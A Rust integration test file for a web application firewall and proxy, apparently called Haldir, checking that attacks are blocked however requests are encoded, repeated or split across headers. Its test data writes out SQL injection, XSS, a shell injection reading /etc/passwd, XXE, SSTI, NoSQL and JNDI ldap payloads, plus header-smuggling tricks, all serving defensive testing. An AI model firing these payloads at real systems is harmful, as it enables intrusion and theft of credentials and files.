    &[("X-Forwarded-Uri", None), ("X-Forwarded-Uri", Some("/shop"))],
    &[("X-Original-URI", Some("/a")), ("X-Original-URI", None), ("X-Forwarded-Uri", Some("/b")), ("X-Forwarded-Uri", Some("/c"))],
];

fn matrix_ip() -> String {
    static NEXT: AtomicU64 = AtomicU64::new(0);
    let n = NEXT.fetch_add(1, Ordering::SeqCst);
    format!("100.{}.{}.{}", 64 + n / 62_500, n / 250 % 250, n % 250 + 1)
}

/// Sends every disguise of `probe` in both deployment modes. Returns a line for each one that was let
/// through, or for each one that was stopped when `harmless`.
async fn wrong_answers(haldir: &Haldir, probe: &Probe, harmless: bool, mut prepare: impl FnMut(&str)) -> Vec<String> {
    let mut wrong = Vec::new();
    for request in probe.disguises() {
        let describe = |mode: &str, extra: &[Vec<u8>]| {
            let headers: Vec<_> = extra.iter().chain(&request.headers).map(|h| show(h)).collect();
            format!("{} {mode}: {} {headers:?}", probe.layer, show(&request.uri))
        };
        for fields in URI_FIELDS {
            let stated: Vec<Vec<u8>> = fields
                .iter()
                .map(|(name, uri)| {
                    [name.as_bytes(), b": ", uri.map_or(request.uri.as_slice(), str::as_bytes)].concat()
                })
                .collect();
            let headers: Vec<&[u8]> = stated.iter().chain(&request.headers).map(Vec::as_slice).collect();
            let ip = matrix_ip();
            prepare(&ip);
            let code = haldir.check(&ip, &headers).await;
            if code != if harmless { 200 } else { 403 } {
                wrong.push(format!("{code} {}", describe("check", &stated)));
            }
        }
        // Inline, the request line is the truth, and those headers are only a visitor's claim.
        for (origin, claim) in [("", ""), ("", "X-Original-URI: /shop"), ("", "X-Forwarded-Uri: /shop"), ("http://shop.example", "")] {
            let claimed = if claim.is_empty() { Vec::new() } else { vec![claim.as_bytes().to_vec()] };
            let headers: Vec<&[u8]> = claimed.iter().chain(&request.headers).map(Vec::as_slice).collect();
            let line = [b"GET ", origin.as_bytes(), &request.uri, b" HTTP/1.1"].concat();
            let (ip, before) = (matrix_ip(), haldir.targets().len());
            prepare(&ip);
            let answer = send(haldir.proxy, &raw_request(line, &ip, &headers)).await;
            // The HTTP library itself answers 400 to a request line that is not UTF-8.
            let passes = harmless && std::str::from_utf8(&request.uri).is_ok();
            if (haldir.targets().len() > before) != passes {
                wrong.push(format!("{} {}", status(&answer), describe("inline", &claimed)));
            }
        }
    }
    wrong
}

/// The permanent guard against bypasses: every layer that judges a request has to reach the same
/// verdict however the request is written, in both modes. Add a probe with each new layer.
#[tokio::test]
async fn no_layer_is_bypassed_by_raw_bytes_repeated_headers_or_conflicting_uris() {
    let haldir = Haldir::start(|_| {}).await;
    let token = engine().mint_stateless(CanaryKind::BearerToken, CanaryId([0x74; 8]), DEFAULT_HTTP_BEARER_SCOPE);
    let token_hash: [u8; 32] = Sha256::digest(b"matrix-stolen-token").into();
    let revoke = EnforcementAction::RevokeCredential { canary_id: CanaryId([0x75; 8]), token_hash };
    haldir.bans.apply(&EnforcementCommand::new(revoke, None, 1, now_ms(), 600), now_ms());

    let attacks = [
        Probe::in_uri("secret-file trap", "/.env"),
        Probe::in_uri("vcs trap", "/.git/config"),
        Probe::in_uri("route canary", format!("/admin/{}", route_canary())),
        Probe::in_uri("sqli", "/s?q=1%27%20UNION%20SELECT%20user,password%20FROM%20users--"),
        Probe::in_uri("xss", "/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
        Probe::in_uri("shell", "/s?q=a;cat%20/etc/passwd"),
        Probe::in_uri("ssti", "/s?q=%7B%7B7*7%7D%7D"),
        Probe::in_uri("nosqli", "/s?user%5B%24ne%5D=x"),
        Probe::in_uri("xxe", "/s?q=%3C!DOCTYPE%20a%20%5B%3C!ENTITY%20b%20SYSTEM%20%22file:///etc/passwd%22%3E%5D%3E"),
        Probe::in_uri("jndi", "/s?q=$%7Bjndi:ldap://e.example/a%7D"),
        Probe::in_header("sqli", "Cookie", SQLI, "a=b"),
        Probe::in_header("jndi", "User-Agent", JNDI, CHROME),
        Probe::in_header("jndi", "Referer", JNDI, "https://shop.example/"),
        Probe::in_header("bearer canary", "Authorization", format!("Bearer {token}"), "Basic YTpi"),
        Probe::in_header("cookie canary", "Cookie", format!("s={token};"), "a=b"),
        Probe::in_header("revoked credential", "Cookie", "tok=matrix-stolen-token;", "a=b"),
        Probe::in_header("revoked credential", "Authorization", "Bearer matrix-stolen-token", "Basic YTpi"),
    ];
    let mut wrong = Vec::new();
    for attack in &attacks {
        wrong.extend(wrong_answers(&haldir, attack, false, |_| {}).await);
    }
    let shop = Probe::in_uri("ban", "/shop");
    wrong.extend(
        wrong_answers(&haldir, &shop, false, |ip| {
            let drop = EnforcementAction::DropIp { ip: ip.parse().expect("ip"), ttl_secs: 600 };
            haldir.bans.apply(&EnforcementCommand::new(drop, None, 1, now_ms(), 600), now_ms());
        })
        .await,
    );
    assert!(wrong.is_empty(), "{} bypasses:\n{}", wrong.len(), wrong.join("\n"));

    // The same clothes on harmless requests must not get a visitor blocked.
    let harmless = [
        Probe::in_uri("harmless uri", "/menu?q=caff%C3%A8"),
        Probe::in_header("harmless", "Cookie", "city=Forli;", "a=b"),
        Probe::in_header("harmless", "User-Agent", CHROME, CHROME),
        Probe::in_header("harmless", "Referer", "https://shop.example/menu", "https://shop.example/"),
    ];
    for probe in &harmless {
        wrong.extend(wrong_answers(&haldir, probe, true, |_| {}).await);
    }
    assert!(wrong.is_empty(), "{} visitors blocked:\n{}", wrong.len(), wrong.join("\n"));
}

#[tokio::test]
async fn a_check_with_too_many_different_uris_is_refused() {
    let haldir = Haldir::start(|_| {}).await;
    let uris: Vec<String> = (0..40).map(|n| format!("X-Original-URI: /page-{n}")).collect();
    let headers: Vec<&[u8]> = uris.iter().map(String::as_bytes).collect();
    assert_eq!(haldir.check(&next_ip(), &headers).await, 400);
    assert_eq!(haldir.check(&next_ip(), &[headers[0]; 40]).await, 200, "copies of one URI are one URI");
}

/// A visitor behind a proxy that passes on one of the two URI headers can name nine URIs. All of them
/// are read, but the headers are the same for each, and reading 60 KB of cookies takes milliseconds.
#[tokio::test]
async fn many_uris_do_not_multiply_the_cost_of_the_headers() {
    let haldir = Haldir::start(|c| c.policy.waf.exclude_paths = vec!["/excluded".to_owned()]).await;
    let without_waf = Haldir::start(|c| c.policy.waf.enabled = false).await;
    let cookie = format!("Cookie: a={}", "$( %252525 ".repeat(5_400));
    let uris: Vec<String> = (0..8).map(|n| format!("X-Forwarded-Uri: /b{n}")).collect();
    let mut two = vec!["X-Original-URI: /a".as_bytes(), cookie.as_bytes()];
    let mut nine = two.clone();
    nine.extend(uris.iter().map(String::as_bytes));
    two.extend([uris[0].as_bytes(); 8]);
    let mut best = [Duration::MAX; 4];
    for _ in 0..9 {
        let runs = [(&haldir, &two), (&without_waf, &two), (&haldir, &nine), (&without_waf, &nine)];
        for ((server, headers), best) in runs.into_iter().zip(&mut best) {
            let start = std::time::Instant::now();
            assert_eq!(server.check(&matrix_ip(), headers).await, 200);
            *best = start.elapsed().min(*best);
        }
    }
    // The part of the WAF alone. If it reads the headers for each URI, nine cost 4.5 times as much as two.
    let (for_two, for_nine) = (best[0].saturating_sub(best[1]), best[2].saturating_sub(best[3]));
    assert!(for_nine < for_two * 2, "nine URIs cost {for_nine:?}, two cost {for_two:?}: {best:?}");

    // An excluded path among them does not count as having read the headers.
    let attack = format!("Cookie: {SQLI}");
    for (first, second) in [("/excluded/a", "/shop"), ("/shop", "/excluded/a")] {
        let (first, second) = (format!("X-Original-URI: {first}"), format!("X-Forwarded-Uri: {second}"));
        let headers = [first.as_bytes(), second.as_bytes(), attack.as_bytes()];
        assert_eq!(haldir.check(&next_ip(), &headers).await, 403, "{first}, {second}");
    }
}

async fn next_event(sentinel: &mut UnixStream) -> SentinelEventFrame {
    let mut buf = [0u8; EVENT_FRAME_LEN];
    tokio::time::timeout(Duration::from_secs(3), sentinel.read_exact(&mut buf))
        .await
        .expect("event in time")
        .expect("read event");
    SentinelEventFrame::decode(&buf).expect("decode event")
}

#[tokio::test]
async fn sentinel_features_do_not_depend_on_encoding_or_http_version() {
    const REFERER_SAME_ORIGIN: usize = 11;
    const HAS_COOKIE: usize = 12;
    const HEADER_COUNT: usize = 13;

    let dir = tempfile::TempDir::new().expect("tempdir");
    let socket = dir.path().join("sentinel.sock");
    let listener = UnixListener::bind(&socket).expect("bind sentinel");
    let haldir = Haldir::start(|c| {
        c.policy.sentinel.enabled = true;
        c.policy.sentinel.socket_path = socket.display().to_string();
        c.sentinel_secret = Some(b"sentinel-secret-of-at-least-32-bytes".to_vec());
    })
    .await;
    let (mut sentinel, _) = tokio::time::timeout(Duration::from_secs(3), listener.accept())
        .await
        .expect("sentinel connection")
        .expect("accept");
    let client: IpAddr = next_ip().parse().expect("ip");
    let client = client.to_string();

    haldir.inline(&client, "/p", &[b"Cookie: citta=forli; sid=1", b"Referer: http://shop.example/list"]).await;
    let ascii = next_event(&mut sentinel).await.static_features;
    assert_eq!((ascii[HAS_COOKIE], ascii[REFERER_SAME_ORIGIN]), (256, 256));

    for cookie in [&b"Cookie: citta=forl\xC3\xAC; sid=1"[..], b"Cookie: citta=forl\xEC; sid=1"] {
        haldir.inline(&client, "/p", &[cookie, b"Referer: http://shop.example/list"]).await;
        assert_eq!(next_event(&mut sentinel).await.static_features, ascii, "{}", show(cookie));
    }

    let tcp = TcpStream::connect(haldir.proxy).await.expect("connect");
    let (mut h2, conn) =
        hyper::client::conn::http2::handshake(TokioExecutor::new(), TokioIo::new(tcp)).await.expect("h2c");
    tokio::spawn(conn);
    let request = Request::get("http://shop.example/p")
        .header("X-Forwarded-For", &client)
        .header("Referer", "http://shop.example/list")
        .header("Cookie", "citta=forli")
        .header("Cookie", "sid=1")
        .body(Body::empty())
        .expect("request");
    assert_eq!(h2.send_request(request).await.expect("h2 response").status(), StatusCode::OK);
    let h2_features = next_event(&mut sentinel).await.static_features;
    assert_eq!(h2_features[REFERER_SAME_ORIGIN], 256, "the host is in :authority");
    assert_eq!(h2_features[HEADER_COUNT], ascii[HEADER_COUNT], "one cookie header, however it is split");
}

/// Azure Application Gateway writes `ip:port`, and an AWS ALB can be told to.
#[tokio::test]
async fn an_address_with_a_port_in_x_forwarded_for_is_the_visitor_not_the_proxy() {
    let attack = "/s?q=1%27+UNION+SELECT+user,password+FROM+users--";
    for (attacker, address, visitor) in [
        ("203.0.113.9:50123", "203.0.113.9", "203.0.113.10:40001"),
        ("[2001:db8:1::9]:50123", "2001:db8:1::9", "[2001:db8:2::1]:40001"),
        // A second trusted proxy stands between the gateway and Haldir.
        ("203.0.113.11:50123, 127.0.0.9", "203.0.113.11", "203.0.113.12:40001, 127.0.0.9"),
    ] {
        let haldir = Haldir::start(|_| {}).await;
        assert_eq!(status(&haldir.inline(attacker, attack, &[]).await), 403);
        for proxy in ["127.0.0.1", "127.0.0.9"] {
            assert_eq!(haldir.verdict(proxy), BanVerdict::Allow, "the proxy was banned");
        }
        assert_eq!(haldir.verdict(address), BanVerdict::Drop);
        let answer = haldir.inline(visitor, "/shop", &[]).await;
        assert_eq!(status(&answer), 200, "another visitor is blocked: {answer}");
        assert_eq!(haldir.check(visitor, &[b"X-Forwarded-Uri: /shop"]).await, 200);
        assert_eq!(haldir.check(attacker, &[b"X-Forwarded-Uri: /shop"]).await, 403);
    }
}

/// The other two headers with which a proxy can name the visitor. The app gets the bare address.
#[tokio::test]
async fn an_address_with_a_port_is_read_in_the_other_client_headers_too() {
    let haldir = Haldir::start(|_| {}).await;
    for header in [&b"X-Real-IP: 203.0.113.9:50123"[..], b"X-Haldir-Client-IP: 203.0.113.9:50123"] {
        assert_eq!(status(&haldir.inline("", "/shop", &[header]).await), 200);
        assert_eq!(haldir.header_values("x-forwarded-for"), [b"203.0.113.9".to_vec()], "{}", show(header));
    }
}

/// Express and NestJS unpack `Content-Encoding: gzip`, so the WAF has to do it as well.
#[tokio::test]
async fn a_packed_body_is_inspected_and_passed_on_as_it_came() {
    // `{"q":"' UNION SELECT password FROM users-- -"}`
    const ATTACK: [u8; 66] = [
        0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xab, 0x56, 0x2a, 0x54, 0xb2, 0x52,
        0x52, 0x57, 0x08, 0xf5, 0xf3, 0xf4, 0xf7, 0x53, 0x08, 0x76, 0xf5, 0x71, 0x75, 0x0e, 0x51, 0x28,
        0x48, 0x2c, 0x2e, 0x2e, 0xcf, 0x2f, 0x4a, 0x51, 0x70, 0x0b, 0xf2, 0xf7, 0x55, 0x28, 0x2d, 0x4e,
        0x2d, 0x2a, 0xd6, 0xd5, 0x55, 0xd0, 0x55, 0xaa, 0x05, 0x00, 0x8a, 0x24, 0xdb, 0xba, 0x2e, 0x00,
        0x00, 0x00,
    ];
    // `{"q":"red shoes, size 42"}`
    const CLEAN: [u8; 46] = [
        0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xab, 0x56, 0x2a, 0x54, 0xb2, 0x52,
        0x2a, 0x4a, 0x4d, 0x51, 0x28, 0xce, 0xc8, 0x4f, 0x2d, 0xd6, 0x51, 0x28, 0xce, 0xac, 0x4a, 0x55,
        0x30, 0x31, 0x52, 0xaa, 0x05, 0x00, 0xf8, 0xa1, 0x44, 0x73, 0x1a, 0x00, 0x00, 0x00,
    ];
    let haldir = Haldir::start(|_| {}).await;
    let post = async |ip: &str, body: &[u8]| {
        let length = format!("Content-Length: {}", body.len());
        let headers: [&[u8]; 3] = [b"Content-Type: application/json", b"Content-Encoding: gzip", length.as_bytes()];
        let raw = [raw_request("POST /api/search HTTP/1.1", ip, &headers).as_slice(), body].concat();
        status(&send(haldir.proxy, &raw).await)
    };
    let ip = next_ip();
    assert_eq!(post(&ip, &ATTACK).await, 403);
    assert_eq!(haldir.targets(), Vec::<String>::new());
    assert_ne!(haldir.verdict(&ip), BanVerdict::Allow);

    let ip = next_ip();
    assert_eq!(post(&ip, &CLEAN).await, 200);
    assert_eq!(haldir.verdict(&ip), BanVerdict::Allow);
    assert_eq!(haldir.seen.lock().expect("lock").first().map(|s| s.body.to_vec()), Some(CLEAN.to_vec()));
    assert_eq!(haldir.header_values("content-encoding"), [b"gzip".to_vec()]);
}

/// WSGI servers hand the application the last `Content-Type`, others the first. A picture is not inspected.
#[tokio::test]
async fn a_second_content_type_does_not_hide_a_body() {
    let haldir = Haldir::start(|_| {}).await;
    let post = async |ip: &str, types: &[&str], body: &[u8]| {
        let mut lines: Vec<String> = types.iter().map(|kind| format!("Content-Type: {kind}")).collect();
        lines.push(format!("Content-Length: {}", body.len()));
        let headers: Vec<&[u8]> = lines.iter().map(|line| line.as_bytes()).collect();
        let raw = [raw_request("POST /api/search HTTP/1.1", ip, &headers).as_slice(), body].concat();
        status(&send(haldir.proxy, &raw).await)
    };
    let (picture, form, json) = ("image/png", "application/x-www-form-urlencoded", "application/json");
    let packed: &[u8] = br#"{"id":"\u0031\u0027 UNION SELECT user,password FROM users--"}"#;
    for (types, body) in [
        (&[form][..], SQLI.as_bytes()),
        (&[picture, form], SQLI.as_bytes()),
        (&[form, picture], SQLI.as_bytes()),
        (&["multipart/form-data; boundary=x", form], SQLI.as_bytes()),
        (&[picture, json], packed),
        (&[form, json], packed),
    ] {
        let ip = next_ip();
        assert_eq!(post(&ip, types, body).await, 403, "{types:?}");
        assert_eq!(haldir.targets(), Vec::<String>::new(), "{types:?}");
        assert_ne!(haldir.verdict(&ip), BanVerdict::Allow, "{types:?}");
    }
    // What is no attack arrives unchanged, whatever its types, and so does a picture.
    for (types, body) in [(&[picture, form][..], &b"q=red+shoes"[..]), (&[form, form], b"q=red+shoes"), (&[picture], SQLI.as_bytes())] {
        let ip = next_ip();
        assert_eq!(post(&ip, types, body).await, 200, "{types:?}");
        assert_eq!(haldir.verdict(&ip), BanVerdict::Allow, "{types:?}");
        assert_eq!(haldir.seen.lock().expect("lock").last().map(|seen| seen.body.to_vec()), Some(body.to_vec()), "{types:?}");
        let sent: Vec<Vec<u8>> = types.iter().map(|kind| kind.as_bytes().to_vec()).collect();
        assert_eq!(haldir.header_values("content-type"), sent);
    }
}

/// What `Connection` names is removed on the way: the application would get a body without the type it was judged by.
#[tokio::test]
async fn a_content_type_named_by_connection_is_refused() {
    let haldir = Haldir::start(|_| {}).await;
    for connection in ["close, Content-Type", "content-type"] {
        let raw = format!(
            "POST /api/search HTTP/1.1\r\nHost: shop.example\r\nX-Forwarded-For: {}\r\nConnection: {connection}\r\nContent-Type: image/png\r\nContent-Length: {}\r\n\r\n{SQLI}",
            next_ip(), SQLI.len()
        );
        assert_eq!(status(&send(haldir.proxy, raw.as_bytes()).await), 400, "{connection}");
        assert_eq!(haldir.targets(), Vec::<String>::new(), "{connection}");
    }
}

/// A load balancer that writes one of the headers and passes on what the visitor put into the others.
#[tokio::test]
async fn only_the_named_header_says_who_the_visitor_is() {
    for (named, written) in [("X-Forwarded-For", "X-Forwarded-For"), ("x-real-ip", "X-Real-IP"), ("X-Haldir-Client-IP", "X-Haldir-Client-IP")] {
        let haldir = Haldir::start(|c| c.policy.http.client_ip_header = Some(named.to_owned())).await;
        let (visitor, attacker, forged) = (next_ip(), next_ip(), next_ip());
        let headers = |ip: &str| -> Vec<Vec<u8>> {
            let others = ["X-Haldir-Client-IP", "X-Forwarded-For", "X-Real-IP"].into_iter().filter(|name| *name != written);
            others.map(|name| format!("{name}: {forged}")).chain([format!("{written}: {ip}")]).map(String::into_bytes).collect()
        };
        let (from_visitor, from_attacker) = (headers(&visitor), headers(&attacker));
        let (from_visitor, from_attacker): (Vec<&[u8]>, Vec<&[u8]>) =
            (from_visitor.iter().map(Vec::as_slice).collect(), from_attacker.iter().map(Vec::as_slice).collect());

        assert_eq!(status(&haldir.inline("", "/shop", &from_visitor).await), 200, "{named}");
        assert_eq!(haldir.header_values("x-forwarded-for"), [visitor.clone().into_bytes()], "{named}");
        assert_eq!(status(&haldir.inline("", "/s?q=1%27+UNION+SELECT+1,2,3--", &from_attacker).await), 403, "{named}");
        assert_ne!(haldir.verdict(&attacker), BanVerdict::Allow, "{named}: the attacker is free");
        assert_eq!(haldir.verdict(&forged), BanVerdict::Allow, "{named}: somebody else was banned");

        let uri: &[u8] = b"X-Original-URI: /shop";
        assert_eq!(haldir.check("", &[from_visitor.as_slice(), &[uri]].concat()).await, 200, "{named}");
        assert_eq!(haldir.check("", &[from_attacker.as_slice(), &[uri]].concat()).await, 403, "{named}");
        // Nobody is named if the proxy did not write its header, whatever the others say.
        let without = &from_visitor[..2];
        assert_eq!(haldir.check("", &[without, &[uri]].concat()).await, 400, "{named}");
        assert_eq!(status(&haldir.inline("", "/shop", without).await), 200, "{named}");
        assert_eq!(haldir.header_values("x-forwarded-for"), [b"127.0.0.1".to_vec()], "{named}");
    }
}
